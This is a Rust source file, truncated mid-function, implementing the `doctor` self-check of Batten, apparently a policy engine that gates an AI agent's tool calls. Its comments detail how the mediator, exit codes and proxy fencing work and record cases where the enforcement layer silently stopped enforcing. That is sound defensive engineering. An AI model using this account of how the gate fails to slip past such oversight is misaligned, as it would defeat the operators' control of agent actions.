//! `batten doctor` — the designated post-install self-check (house-style §12).
//!
//! It answers one question: **can Batten do its job in this repository?** Not
//! "is the policy any good" — that is `config lint`'s question and it renders a
//! verdict. Keeping the two apart is what lets `doctor` promise something
//! stronger than a convention.
//!
//! # `doctor` never returns a policy verdict
//!
//! Every failure it can report — no config, an unparseable one, a working
//! directory that is not a repository — is the *config or usage* class, so
//! `doctor` returns [`ExitCode::Success`] or [`ExitCode::Usage`] and never
//! [`ExitCode::Violation`]. That is deliberate rather than incidental: a
//! diagnostic that could emit `2` would be read by a mediating harness as a
//! deny, and "your checkout is misconfigured" is not "policy says no" (§7).
//! [`crate::doctor::tests`] and the end-to-end suite both pin it.
//!
//! This is also why `config lint` is *not* one of the diagnostics, tempting as
//! it is: a smell is exit `2` when `config lint` reports it, and folding it in
//! here would force either a code collision or two different answers to the same
//! question.
//!
//! # Output is byte-stable and carries no paths
//!
//! A check reports a name, a boolean, and — when it fails — a **stable reason
//! id**, never the underlying message. Messages carry absolute paths, which
//! differ per machine and would defeat byte-stability (§6) while leaking the
//! layout of someone's disk into a log (rule 4).
//!
//! Not to be confused with `mise-tasks/doctor.sh`, which gates *this repository's*
//! own provisioning (the bats submodule, rustup cross targets). That one is
//! repo tooling; this is the product verb.

use crate::fsio::files::FilesAt as _;
use crate::fsio::reads::ReadsAt as _;
use crate::handler::HandlerExt as _;
use crate::hook::HarnessExt as _;
use crate::hook::HarnessWiringExt as _;
use crate::rules::RuleExt as _;
use std::collections::BTreeSet;
use std::io::Write;
use std::path::{Path, PathBuf};

use anyhow::Result;

use crate::config_model::Rule;
use crate::exit::ExitCode;
use crate::loader::{config, resolve};
use crate::wiring::{committed_events, entries_under};
use crate::{git, hook, wiring};

/// One diagnostic's outcome.
///
/// The reason is a stable id rather than the error text, so the report is
/// byte-stable across machines and never carries a path.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
pub struct Check {
    /// The diagnostic's stable name.
    pub name: &'static str,
    /// Whether it passed.
    pub ok: bool,
    /// A stable reason id when it failed; absent when it passed.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub reason: Option<&'static str>,
    /// WHICH declared thing failed, when the class alone cannot be acted on.
    ///
    /// **A diagnosis nobody can act on is a sensor, not a check** (CLOUD-1317).
    /// `program-not-on-path` named a class and no member, so a reader learned
    /// that one of twelve `command` rows could not run and had to re-derive
    /// which — measured on this repository, where `hk` resolves only under
    /// `mise exec` and the bare token said so to nobody.
    ///
    /// **These are DECLARED IDENTIFIERS, never content**, which is what keeps
    /// non-negotiable rule 4 intact: a program name and a rule id come out of
    /// the consumer's own committed `batten.toml`, so emitting them republishes
    /// a value the reader already has rather than lifting a byte out of a file
    /// the check read. That is the same line `doctor hooks` already draws when it
    /// names a harness and an event but counts siblings rather than naming them.
    ///
    /// Sorted and deduplicated at construction, so §6 byte-stability does not
    /// depend on the order a walk happened to yield.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub subjects: Vec<String>,
}

impl Check {
    const fn passed(name: &'static str) -> Self {
        Check {
            name,
            ok: true,
            reason: None,
            subjects: Vec::new(),
        }
    }

    const fn failed(name: &'static str, reason: &'static str) -> Self {
        Check {
            name,
            ok: false,
            reason: Some(reason),
            subjects: Vec::new(),
        }
    }

    /// The same failure, naming the declared subjects a reader must act on.
    fn failed_naming(
        name: &'static str,
        reason: &'static str,
        subjects: impl IntoIterator<Item = String>,
    ) -> Self {
        let mut subjects: Vec<String> = subjects.into_iter().collect();
        subjects.sort();
        subjects.dedup();
        Check {
            name,
            ok: false,
            reason: Some(reason),
            subjects,
        }
    }

    /// The pointer line this check renders as (§6), without a trailing newline.
    #[must_use]
    pub fn line(&self) -> String {
        match self.reason {
            Some(reason) if !self.subjects.is_empty() => {
                format!("{} failed {reason} {}", self.name, self.subjects.join(" "))
            }
            Some(reason) => format!("{} failed {reason}", self.name),
            None => format!("{} ok", self.name),
        }
    }

    /// This check as the class a failing one belongs to, or `None` when it
    /// passed (CLOUD-2078): its name, its reason and its subjects as pointers.
    #[must_use]
    pub fn finding(&self) -> Option<crate::refusal::Refusal> {
        Some(workspace_finding(self.name, self.reason?, &self.subjects))
    }
}

/// A failing check or `[[startup]]` row as `workspace state broken`, from its
/// name, reason and declared subjects: the one constructor both inline readers
/// and a recorded outcome surfaced later go through (CLOUD-2840).
#[must_use]
pub fn workspace_finding(name: &str, reason: &str, declared: &[String]) -> crate::refusal::Refusal {
    let subjects = finding_subjects(name, reason, declared);
    // A MISSING CONFIG IS NOT A BROKEN ONE (CLOUD-2657): `startup --repair`
    // repairs what a config declares, and there is none, so the class's own
    // routes would loop. The route keeps `run batten init` on every firing;
    // the fix replaces the class's `Do:` on the full arm.
    if reason != "config-missing" {
        return workspace_refusal(&subjects, crate::refusal::Fix::None);
    }
    let fix = crate::refusal::Fix::Run(INIT_REMEDY.to_owned());
    workspace_refusal(&subjects, fix).with_command_route("batten init")
}

/// The subjects a failing doctor check or startup row carries, in that order.
#[must_use]
pub fn finding_subjects(
    name: &str,
    reason: &str,
    declared: &[String],
) -> Vec<crate::verdict::Subject> {
    let mut subjects = vec![
        crate::verdict::artifact(name),
        crate::verdict::artifact(reason),
    ];
    subjects.extend(
        declared
            .iter()
            .map(|subject| crate::verdict::artifact(subject)),
    );
    subjects
}

/// `workspace state broken` over `subjects` (CLOUD-2078).
#[must_use]
pub fn workspace_refusal(
    subjects: &[crate::verdict::Subject],
    fix: crate::refusal::Fix,
) -> crate::refusal::Refusal {
    let class = crate::error::Native::WorkspaceStateBroken;
    crate::refusal::Refusal::engine(class, subjects, fix)
}

/// The full arm's `Do:` for a missing config (CLOUD-2657). Plain words, and a
/// different text from the `batten init` route, since a fix equal to a route's
/// target is dropped as already said.
const INIT_REMEDY: &str = "run batten init to write the missing batten.toml, then batten doctor";

/// One `diagnose` check. A stable reason id, never the error text, so the
/// rendering carries no filesystem path.
///
/// Forwards to [`Check::line`] rather than restating it: CLOUD-371 unifies
/// which types may reach the data channel, never what any of them renders, so
/// the bytes here are the bytes this type already emitted.
impl crate::output::Line for Check {
    fn line(&self) -> String {
        Check::line(self)
    }
}

/// The whole diagnosis, as the `-J` data channel renders it.
///
/// Deliberately carries no timestamp, no duration and no path: identical input
/// must yield identical bytes (§6).
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
pub struct Report {
    /// The running binary's version.
    pub version: &'static str,
    /// The content hash of the governing config surface (CLOUD-32), when it
    /// could be computed.
    ///
    /// Absent rather than empty when the config did not load or a tracked path
    /// is unreadable: a placeholder would be a *stable* value over an unknown
    /// surface, which is exactly what the epoch exists to prevent. `doctor` does
    /// not fail on that — the `config` check above already names the cause, and
    /// a diagnostic that could exit 3 for a missing file would stop being the
    /// config-or-usage-only verb §7 needs it to be.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub config_epoch: Option<String>,
    /// Whether every diagnostic passed.
    pub ok: bool,
    /// Each diagnostic, in a fixed order.
    pub checks: Vec<Check>,
    /// The presets this checkout's files call for and no row enables (task
    /// #49). Advice: it never moves [`Report::ok`].
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub suggestions: Vec<&'static str>,
}

impl Report {
    /// The exit code this report maps to.
    ///
    /// [`ExitCode::Violation`] is unreachable by construction — see the module
    /// docs. The range is the guarantee, not the branch.
    #[must_use]
    pub fn code(&self) -> ExitCode {
        if self.ok {
            ExitCode::Success
        } else {
            ExitCode::Usage
        }
    }
}

/// The committed authority is present, parses, and resolves through the §8
/// chain — including the `min_batten_version` gate (CLOUD-33).
const CONFIG: &str = "config";
/// The working directory is inside a git repository with a derivable root.
///
/// Not cosmetic: `--config-from` (CLOUD-31) and the receipt verbs both resolve
/// against it, so a checkout where this fails is one where those silently have
/// nothing to stand on.
const GIT_REPO: &str = "git-repo";
/// This harness's plan/todo surface has been SURVEYED — which is a different
/// question from whether it has one (CLOUD-472).
const PLAN_SURFACE: &str = "plan-surface";
/// This checkout's commit path runs the gate (CLOUD-1398).
///
/// **A SUB-VERB ONLY, and never a row in the bare report** — which is the
/// opposite of where this landed first, corrected by the suite rather than by
/// argument. The reasoning that put it in the report was that a clone's commit
/// path is a property of the CHECKOUT rather than of the world: byte-stable
/// across machines, the same class as [`GIT_REPO`], unlike [`Mediator`] and
/// [`Egress`] which answer about this container. That is right about the
/// PREDICATE and wrong about the REPORT.
///
/// `container-health` renders [`diagnose`] at session start, so a row here makes
/// every checkout with no git hooks announce itself as unhealthy. Batten
/// requires git hooks of nobody — whether a consumer's commit path should run a
/// gate is that consumer's judgement, and minting it in `crates/batten` is
/// non-negotiable rule 1's violation. Measured: it reddened
/// `contract_drift::a_session_seeded_at_session_start_is_silent_and_stays_silent`
/// over a fixture that has no hooks and wants none.
///
/// So the split is the same one the whole engine is built on. The PREDICATE is
/// repo-agnostic and lives here, reachable as `doctor commit-gate`. The
/// JUDGEMENT lives in the consumer's own `[[startup]]` row — this repository
/// declares `commit-gate-installed` against it, and every other adopter is
/// untouched.
///
/// # What it is NOT
///
/// Not a claim that the gate PASSES — only that a commit in this clone runs it.
/// `mise-tasks/doctor.sh` asks the stronger question (can the hook resolve its
/// runner) by executing the hook under a probe, which a `read` verb may not do
/// (§5, CLOUD-170). This stats, exactly as [`on_path`] does and for the same
/// reason.
const COMMIT_GATE: &str = "commit-gate";
/// Every `command`-kind rule names a program the spawn can reach — on `PATH`, or
/// through the project's pin.
///
/// A missing binary is otherwise discovered at `enforce` time, mid-run, as a
/// failure of the gate rather than of the setup. §9 is explicit that a rule
/// "names a command already on the operator's PATH" — this is the probe that
/// says whether that premise holds, before anything depends on it.
const COMMAND_PROGRAMS: &str = "command-programs";
/// The pin's memoised program set is either absent or able to answer.
///
/// Its own row rather than a mode of [`COMMAND_PROGRAMS`] (CLOUD-1324): a record
/// that stopped validating and a program that was never installed are different
/// faults with different repairs, and reporting either as the other sends a
/// reader to the wrong one.
const PIN_RECORD: &str = "pin-record";
/// The declared evidence capability is readable, or says why not (CLOUD-1035).
///
/// Emitted only where a transcript is DECLARED, which is what keeps the row a
/// diagnosis rather than a fixed line every repository carries.
const TRANSCRIPT: &str = "transcript";
/// Every declared `[[hook.handler]]` names a live retirement and resolves to a
/// program that exists (CLOUD-984).
///
/// **Diagnosed here rather than refused at load, and the placement is the
/// decision.** `config::validate` runs on every load including the mediated
/// path, so a handler refused there fails config load — exit 1, which every
/// harness reads as could-not-look and allows. A missing `owner` would disable
/// the engine for every call in the repository. A strictness whose failure mode
/// is "no policy at all" is not a strictness.
///
/// It carries the program-resolution probe for the same reason
/// [`COMMAND_PROGRAMS`] does, and against a measured defect: this repository's
/// only handler row named `mise-tasks/mcp-attach-check`, a file that does not
/// exist, for its whole life. `run_one`'s spawn failed, `Outcome::Broke` allowed
/// as designed, and the guard ran zero times while reading as wired — invisible
/// to both directions of the wiring gate, because it is neither a native
/// registration nor a sibling.
const HOOK_HANDLERS: &str = "hook-handlers";

/// Which engine the hook registrations actually reach (CLOUD-1349).
///
/// **A stale mediator reads exactly like a working one**, which is the worst
/// shape in this model rather than an ordinary bug: silence from the hook is the
/// documented signal that it IS mediating, so an engine enforcing an old rule
/// table and one enforcing the committed table produce identical evidence. Every
/// other defence sits above where this fails — `input.tree.missing` as a channel,
/// `NotAcquired` keeping `Absent` and `Unparsed` apart, `RuleSkipped` reported
/// rather than folded into clean. Measured three times in one container on
/// 2026-09-02.
///
/// **A SUB-VERB, NOT A CHECK IN THE BARE REPORT, AND THE PLACEMENT IS THE WHOLE
/// DECISION.** This landed once inside [`diagnose`] and was refused by `verify`:
/// `crates/batten/tests/it/doctor.rs::this_repository_is_healthy` went red
/// because `land` had rebuilt `target/release/batten` while the installed copy
/// was an hour old. The check was telling the truth. Whether a container's
/// install is current is a property of the WORLD, and bare `doctor` answers a
/// property of the COMMIT — so folding it in made a commit gate answer on install
/// recency. `rules/toolchain.md` records that exact defect for
/// `lock-check`, whose remedy was the same split: the pure gate keeps its
/// question, the world-fact gets its own caller. House style §2 already specifies
/// `doctor <SUB>` for a focused diagnostic, so the shape was available.
///
/// **Content, never the version string, correcting this row's own §2.** Measured:
/// `batten --version` read `0.0.137`, the workspace read `0.0.137`, and that
/// binary refused the tree's own `batten.toml` with `unknown field
/// endpoint_contains`. A config surface moves without a version bump, and on a
/// fast-forward-only trunk that is the ordinary case, so version equality does
/// not discriminate. The digest catches that and every case a version would.
///
/// **Nothing is executed.** `doctor` is `Effect::Read` and the agent allowlist is
/// `filter(effect == read)` with no second list, so spawning a program named by a
/// wiring file would put config-supplied code behind a row any consumer's agent
/// may call — CLOUD-170's actual invariant, and the reason [`on_path`] stats
/// rather than runs. Hashing a file reaches none of it.
///
/// # What this does NOT catch, measured rather than reasoned
///
/// **It compares the INSTALL against the BUILD, not the build against the
/// SOURCE.** When `target/release/batten` is itself behind the tree, both sides
/// of the comparison are equally stale, they agree, and this reports
/// [`Mediator::Current`].
///
/// Measured 2026-09-02, one command apart and while this very row was in flight:
/// `land` rebased onto a `main` that had added a `[[rule.review]]` key, the
/// engine refused the tree's own `batten.toml` with `unknown field`, and
/// `batten doctor mediator` answered `mediator ok`. Both binaries were the same
/// pre-rebase build. That is the fourth staleness occurrence in one container
/// that day and the first this check missed.
///
/// **Stated here rather than left for a reader to discover**, because a check
/// that silently answers a narrower question than its name suggests is the very
/// shape this file is against: a dead gate and a clean tree are byte-identical on
/// the decision surface. What is bought is the ORIGINAL measured failure — an
/// image-baked or hand-installed binary against a tree that builds a different
/// one — which is the case that ran unnoticed for six hours.
///
/// Closing the remainder needs a predicate over *build freshness* that is still a
/// read: comparing a binary's mtime against its sources is the obvious candidate
/// and is not obviously sound, since a rebase touches files cargo would not
/// rebuild from, so it trades this false negative for a false positive. That is a
/// separate predicate with its own design, not a tightening of this one.
///
/// # The separate predicate, now built (CLOUD-1630)
///
/// [`build_is_behind_source`] is that predicate, and it is a SECOND question
/// asked alongside this one rather than a widening of it —
/// [`Mediator::BuildBehindSource`] is its own verdict so the two repairs stay
/// distinguishable, the split CLOUD-1324 made between `pin-record` and
/// `command-programs` for the same reason.
///
/// **The paragraph above is why it is scoped, and the scoping is the whole
/// design.** Measured 2026-09-07 on a checkout one branch switch old: 5 source
/// files of 342 were newer than the artifact, and THREE of the five were under
/// `tests/`, which the release binary does not contain. An unscoped mtime
/// predicate would have reported stale over a current binary — exactly the false
/// positive the paragraph above predicts. Comparing only what feeds the artifact
/// removes it.
///
/// **A residual false positive is accepted, on an asymmetry that paragraph does
/// not weigh.** A source file can still take a fresh mtime with unchanged
/// content on an A→B→A branch round trip. The cost of that is one unnecessary
/// `batten engine install`, which is idempotent and cheap. The cost of the
/// false NEGATIVE it replaces is an entire unenforced session — `config.rs`'s
/// own record has three mediated gates permitting for a whole session and six
/// commits carrying a denied trailer reaching the remote. Those are not
/// symmetric, and treating them as symmetric is what kept this green.
///
/// The content-based form — a digest of the sources embedded at build time —
/// has neither false direction and is the right long-term predicate. It needs a
/// build script and a changed build graph, so it is filed rather than bundled
/// into an urgent fix.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize)]
#[serde(rename_all = "kebab-case", tag = "state")]
pub enum Mediator {
    /// The resolved binary is byte-identical to this tree's build.
    Current,
    /// Both were read and they differ.
    Stale,
    /// The install matches the build, and the BUILD is behind the source
    /// (CLOUD-1630).
    ///
    /// Its own variant rather than a mode of [`Mediator::Stale`], because the
    /// repair differs: `Stale` means reinstall what is already built, this means
    /// rebuild first. Reporting either as the other sends a reader to a command
    /// that cannot fix what they have.
    BuildBehindSource,
    /// This tree does not build a mediator, so there is nothing to compare.
    ///
    /// Distinct from the two below: a consumer checkout is not a failed lookup,
    /// it is a question with no referent.
    NotApplicable,
    /// This tree builds one, but nothing named `batten` resolves on `PATH`.
    Unresolvable,
    /// This tree builds one and the built artifact could not be read.
    Unbuilt,
}

impl Mediator {
    /// The pointer line this renders as, without a trailing newline.
    #[must_use]
    pub const fn line(&self) -> &'static str {
        match self {
            Mediator::Current => "mediator ok",
            Mediator::Stale => "mediator failed mediator-stale",
            Mediator::BuildBehindSource => "mediator failed mediator-build-behind-source",
            Mediator::NotApplicable => "mediator ok not-applicable",
            Mediator::Unresolvable => "mediator failed mediator-unresolvable",
            Mediator::Unbuilt => "mediator failed mediator-unbuilt",
        }
    }

    /// The exit code this maps to.
    ///
    /// [`ExitCode::Violation`] is unreachable, inheriting the promise the parent
    /// makes: a mediating harness reads `2` as a deny, and "your install is out
    /// of date" is not "policy says no".
    #[must_use]
    pub const fn code(&self) -> ExitCode {
        match self {
            Mediator::Current | Mediator::NotApplicable => ExitCode::Success,
            Mediator::Stale
            | Mediator::BuildBehindSource
            | Mediator::Unresolvable
            | Mediator::Unbuilt => ExitCode::Usage,
        }
    }
}

/// `doctor mediator`'s one line, on `Egress`'s reasoning and for its reason.
///
/// Forwards to [`Mediator::line`] rather than restating it: CLOUD-371 unifies which
/// types may reach the data channel, never what any of them renders.
impl crate::output::Line for Mediator {
    fn line(&self) -> String {
        Mediator::line(self).to_owned()
    }
}

/// Whether the agent proxy would carry this container's requests (CLOUD-1399).
///
/// # Why this is a sub-verb and not a check in the bare report
///
/// Bare `doctor` answers a property of the COMMIT. This is a property of the
/// WORLD — two environment variables the hosting platform sets and no repository
/// writes — so it belongs beside [`Mediator`] rather than in the report that has
/// to mean the same thing on every machine.
///
/// # The decision this repository made, and why a partial fence is a failure
///
/// Nothing here may route through the agent proxy. That proxy injects a
/// repo-scoped token, so `api.github.com` answers **403** for third-party tool
/// repos and `mise install` dies naming the tool rather than the proxy. Fencing
/// only the GitHub hosts answers that one symptom and leaves every other request
/// carried — which is why [`Egress::Partial`] is a distinct verdict rather than a
/// shade of ok.
///
/// # Not a widening of `mise-tasks/egress-check.sh`, and deliberately not an edit to it
///
/// That task asks a NARROWER question over a DIFFERENT subject: given two values
/// passed as arguments, will **mise's release resolver** reach `api.github.com`.
/// It answers `ok` or `unfenced`, it matches the host generously — bare,
/// dot-prefixed and wildcard-prefixed entries all read as fenced — and it is
/// correct about its own subject.
///
/// This asks whether **batten** would be proxied, reads the live environment,
/// and defers to [`crate::fetch::is_direct`] for what a no-proxy list means. The
/// two therefore disagree on an input like `*.api.github.com`, which fences a
/// subdomain and not the bare host: generous there, [`Egress::Unfenced`] here.
///
/// Neither should be made to match the other — aligning them would put a second
/// authority in front of one of the two subjects, the class
/// `rules/policy-modules.md` records for the shell tokenizer one layer
/// over. And the task is left UNTOUCHED rather than extended, because
/// `shell edit refused` is right about it: a migration replaces a shell gate, it
/// does not maintain one. The three-way split lives here, in the engine, which is
/// also the only place the ambient read is possible at all.
///
/// **A CHECK RUN THROUGH A TASK RUNNER GRADES THE REPAIRED VALUE, and that is the
/// defect this exists to route around.** It reads the no-proxy variable from
/// inside a process whose env block has already fixed it, so it calls the
/// container fenced while the container's own value is unfenced. `batten` is invoked
/// directly by the setup one-liner and by every hook registration, so this reads
/// what the container actually shipped.
///
/// # Batten honouring the proxy is correct; the values are the defect
///
/// [`crate::fetch::proxy_for`] reading `HTTPS_PROXY` is right — a fetch that
/// ignored it could reach nothing on a host where a proxy is mandatory. So this
/// never proposes ignoring the environment. It reports whether the environment
/// says what the repository declared.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize)]
#[serde(rename_all = "kebab-case", tag = "state")]
pub enum Egress {
    /// No proxy is set, or the no-proxy list bypasses every host.
    Unproxied,
    /// A proxy is set, the GitHub hosts are fenced out of it, and the rest are
    /// not.
    ///
    /// The toolchain resolves, so nothing downstream fails loudly — which is
    /// exactly why this needs a name. It is the state that reads as health.
    Partial,
    /// A proxy is set and the GitHub hosts are not fenced out of it.
    ///
    /// `mise install` fails on the first third-party tool and blames the tool.
    ///
    /// ONLY WHILE A LIVE CREDENTIAL IS THERE TO GO DIRECT WITH: the fence
    /// belonged to the PAT design (CLOUD-2122), and with none the proxy is the
    /// route ([`Egress::Routed`]).
    Unfenced,
    /// A proxy is set, the GitHub hosts are not fenced out of it, and no live
    /// credential would go direct, so the proxy IS the route (CLOUD-2688:
    /// "there is no PAT here; the proxy is the route"). Decided by the
    /// credential exactly as provision decides a removal
    /// (`removals_allowed = credential == Credential::Live`), so the two never
    /// disagree about whether the fence is owed (#1276, where every cloud
    /// container failed its preflight on it).
    Routed,
}

impl Egress {
    /// The pointer line this renders as, without a trailing newline.
    #[must_use]
    pub const fn line(&self) -> &'static str {
        match self {
            Egress::Unproxied | Egress::Routed => "egress ok",
            Egress::Partial => "egress failed egress-partial",
            Egress::Unfenced => "egress failed egress-unfenced",
        }
    }

    /// The exit code this maps to.
    ///
    /// [`ExitCode::Violation`] is unreachable, for [`Mediator::code`]'s reason:
    /// a mediating harness reads `2` as a deny, and "this container's proxy
    /// values are wrong" is not "policy says no". `1` rather than `3` for the
    /// same reason that sibling gives: the invocation was well formed and the
    /// environment is not, which is a usage answer and not an internal failure.
    #[must_use]
    pub const fn code(&self) -> ExitCode {
        match self {
            Egress::Unproxied | Egress::Routed => ExitCode::Success,
            Egress::Partial | Egress::Unfenced => ExitCode::Usage,
        }
    }
}

/// `doctor egress`'s one line. A stable reason id and never the error text, which
/// is what keeps this verb's `--json` byte-stable and free of a filesystem path.
///
/// Forwards to [`Egress::line`] rather than restating it: CLOUD-371 unifies which
/// types may reach the data channel, never what any of them renders.
impl crate::output::Line for Egress {
    fn line(&self) -> String {
        Egress::line(self).to_owned()
    }
}

/// How one rustup target stands, from the toolchain's own on-disk bookkeeping
/// (CLOUD-1753, ported off `mise-tasks/doctor-check.sh`).
///
/// # `rustup target add` is documented as idempotent and is not
///
/// A toolchain can carry a target's FILES — the lib directory, the per-component
/// manifest, an entry in `components` — while `rustup target list --installed`
/// still omits it. That is the shape a prebaked container image leaves behind,
/// and in it `add` neither succeeds nor no-ops: it downloads, hits `detected
/// conflict: lib/rustlib/<target>/lib/lib<x>.rlib`, and rolls back. Every task
/// opening with `rustup target add` then fails for a reason that has nothing to
/// do with the code under test.
///
/// # RUSTUP'S ANSWER DECIDES, NEVER THE FILES — the files are what lie
///
/// Which is why `installed` is an ARGUMENT here rather than a call this function
/// makes. It is the whole reason the decision is separable from the effect that
/// acts on it, and it is what lets every combination be driven against a fixture
/// directory without a toolchain (the shell split for the same reason).
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize)]
#[serde(rename_all = "kebab-case", tag = "state")]
pub enum RustupTarget {
    /// rustup has it. Nothing to do — including when residue is present, because
    /// residue WITH rustup's agreement is simply an installed target.
    Installed,
    /// No residue and rustup does not have it. A plain `add` works.
    Missing,
    /// Residue WITHOUT rustup having it: the conflict state. The residue must be
    /// purged before `add` can succeed.
    Stale,
}

impl RustupTarget {
    /// The stable word this renders as, which is the shell's own vocabulary.
    #[must_use]
    pub const fn line(self) -> &'static str {
        match self {
            RustupTarget::Installed => "ok",
            RustupTarget::Missing => "missing",
            RustupTarget::Stale => "stale",
        }
    }

    /// Whether the residue must be purged before `rustup target add` can work.
    #[must_use]
    pub const fn needs_purge(self) -> bool {
        matches!(self, RustupTarget::Stale)
    }
}

/// Classify one rustup target — the pure half of `batten doctor target`.
///
/// `rustlib` is the toolchain's `lib/rustlib` directory and `installed` is
/// rustup's own answer for this target. **The order is the decision**: rustup
/// having the target ends the question, so residue is only ever read for a target
/// rustup denies. Reading residue first and rustup second would report a
/// perfectly installed target as `Stale` on any toolchain that leaves its files
/// where it put them, which is all of them.
#[must_use]
pub fn rustup_target(
    files: &dyn crate::fsio::files::Files,
    rustlib: &Path,
    target: &str,
    installed: bool,
) -> RustupTarget {
    if installed {
        return RustupTarget::Installed;
    }
    if residue(files, rustlib, target) {
        RustupTarget::Stale
    } else {
        RustupTarget::Missing
    }
}

/// Whether any on-disk trace of `target` survives under `rustlib`.
///
/// Three traces because the shell found three, and ANY of them is enough to
/// collide with the next `add`. The `components` reading is a whole-line match
/// rather than a substring: `rust-std-x86_64-unknown-linux-gnu` contains
/// `rust-std-x86_64-unknown-linux-gn`, so a substring test would report residue
/// for a target that merely prefixes an installed one.
fn residue(files: &dyn crate::fsio::files::Files, rustlib: &Path, target: &str) -> bool {
    if files.is_dir(&rustlib.join(target)) {
        return true;
    }
    if files.exists(&rustlib.join(format!("manifest-rust-std-{target}"))) {
        return true;
    }
    let component = format!("rust-std-{target}");
    files
        .lines_at(rustlib.join("components"))
        .is_ok_and(|mut lines| lines.any(|line| line.is_ok_and(|line| line == component)))
}

/// The lock file name inside the sysroot, so each toolchain queues on its own.
///
/// **Inside the sysroot it protects**, which is the shell's decision carried
/// intact: the resource is the toolchain, every checkout on the machine shares
/// it, and a lock keyed to a clone would let two clones collide on one rustup.
/// A toolchain swap then cannot deadlock on a stale path either, because the path
/// moved with the toolchain.
const TARGET_LOCK: &str = ".batten-target-lock";

/// One rustup invocation, captured.
///
/// Returns the merged output and whether it succeeded. A spawn that could not
/// start at all is `None` — could-not-look, never "the target is absent", which
/// is the reading that would make a broken toolchain look like a missing target.
fn rustup(cache: &crate::run_cache::ParseCache, args: &[&str]) -> Option<(bool, String)> {
    // THROUGH THE PLACED ADAPTER, not a `Command::new` here (review of #928).
    // `doctor` is not on `policy/spawn-adapters.rego`'s table and must not join
    // it: `exec` already owns the child-process boundary, and `piped_argv` is
    // the entry point for a first word that resolves on `PATH` — which is what
    // `rustup` is. `Diagnostics::Keep` is the merge this used to do by hand.
    let invocation: Vec<String> = std::iter::once("rustup")
        .chain(args.iter().copied())
        .map(ToOwned::to_owned)
        .collect();
    let (code, merged) = crate::exec::piped_argv(
        cache,
        cache.cwd(),
        &invocation,
        "",
        crate::exec::Diagnostics::Keep,
        &[],
    )?;
    Some((code == 0, merged))
}

/// Whether rustup itself reports `target` installed.
///
/// A WHOLE-LINE match, for `residue`'s reason one function up: a triple can
/// prefix another, and a substring test would report an uninstalled target as
/// installed the moment a longer sibling arrived.
fn rustup_has(cache: &crate::run_cache::ParseCache, target: &str) -> Option<bool> {
    let (ok, text) = rustup(cache, &["target", "list", "--installed"])?;
    ok.then(|| text.lines().any(|line| line.trim() == target))
}

/// The toolchain's `lib/rustlib`, from rustc's own sysroot.
fn rustlib_dir(cache: &crate::run_cache::ParseCache) -> Option<PathBuf> {
    // `Diagnostics::Drop`, where [`rustup`] one function up takes `Keep`. The
    // return value here is a PATH that gets joined and read, so a notice on
    // stderr folded into it would produce a directory nothing can open — and the
    // caller purges that directory. A diagnostic is not part of the answer when
    // the answer is parsed (`Diagnostics`' own doc says so).
    let argv = ["rustc", "--print", "sysroot"].map(ToOwned::to_owned);
    let (code, stdout) = crate::exec::piped_argv(
        cache,
        cache.cwd(),
        &argv,
        "",
        crate::exec::Diagnostics::Drop,
        &[],
    )?;
    (code == 0).then(|| {
        PathBuf::from(stdout.trim().to_owned())
            .join("lib")
            .join("rustlib")
    })
}

/// Drop every on-disk trace of `target` under `rustlib`.
///
/// Residue is a partial install of a component rustup does not consider
/// installed, **so nothing can be depending on it** — which is what makes
/// dropping it safe rather than destructive, and why this arm is reached only
/// from [`RustupTarget::Stale`]. `rustup target remove` is asked first and its
/// failure ignored on purpose: it is the tidy path, and the whole premise here is
/// that rustup's bookkeeping disagrees with the disk.
fn purge(cache: &crate::run_cache::ParseCache, rustlib: &Path, target: &str) {
    drop(rustup(cache, &["target", "remove", target]));
    drop(cache.files().remove_dir_all(&rustlib.join(target)));
    drop(
        cache
            .files()
            .remove_file_at(rustlib.join(format!("manifest-rust-std-{target}"))),
    );
    let components = rustlib.join("components");
    if let Ok(Ok(all)) = cache
        .files()
        .open(&components)
        .map(crate::fsio::stream::lines_of)
        .map(Iterator::collect::<std::io::Result<Vec<String>>>)
    {
        let component = format!("rust-std-{target}");
        let kept: Vec<&str> = all
            .iter()
            .map(String::as_str)
            .filter(|line| *line != component)
            .collect();
        // REWRITTEN ONLY WHEN A LINE WENT. A rewrite that changed nothing would
        // still rewrite the file, and this file belongs to rustup.
        if kept.len() != all.len() {
            let mut body = kept.join("\n");
            body.push('\n');
            drop(cache.files().replace_at(&components, body));
        }
    }
}

/// The journal family a counted refusal is recorded under (CLOUD-2292).
pub const GAP_FAMILY: &str = "counted-refusal";

/// Record one refusal its rule asked to be counted: the rule, the subject it
/// names and the day.
///
/// **The rule opts in, never the engine** — a module violation's `counted`
/// ([`crate::policy::Violation::counted`]) — so core names no preset's class
/// and an ejected or renamed rule keeps its count. POINTER-ONLY (rule 4): the
/// subject is the refusal's own rendered pointer, never the call's argv, which
/// the refusal does not carry. Silent on every failure, as every recorder on
/// the hook boundary is: a record that cannot be written must not become the
/// reason a call is decided differently.
pub fn record_gap(
    cache: &crate::run_cache::ParseCache,
    root: &Path,
    refusal: &crate::refusal::Refusal,
) {
    if !refusal.is_counted() {
        return;
    }
    let (Ok(git_dir), Ok(today)) = (
        crate::git::store_git_dir(&cache.env(), root),
        crate::waiver::today(&cache.clock()),
    ) else {
        return;
    };
    let line = batten_facts::json::json!({
        "rule": refusal.rule(),
        "subject": refusal.subjects_text(),
        "date": today.text(),
    })
    .to_string();
    let store = crate::record::journal_store(&git_dir, GAP_FAMILY);
    let _ = crate::journal::append_line(cache, &store, &crate::journal::shard_id(root), &line);
}

/// Record one permission event the host sent about a call (CLOUD-2768): the
/// event's token as the rule, `subject` (the tool's name, or for a shell call
/// its first program's), and the day. [`record_gap`]'s journal family, so `doctor
/// gaps` folds these with the refusals. POINTER-ONLY (rule 4): the caller hands
/// in a name, never an argument or the host's `reason`. Silent on every
/// failure, as [`record_gap`] is.
pub fn record_permission_event(
    cache: &crate::run_cache::ParseCache,
    root: &Path,
    event: &str,
    subject: &str,
) {
    let (Ok(git_dir), Ok(today)) = (
        crate::git::store_git_dir(&cache.env(), root),
        crate::waiver::today(&cache.clock()),
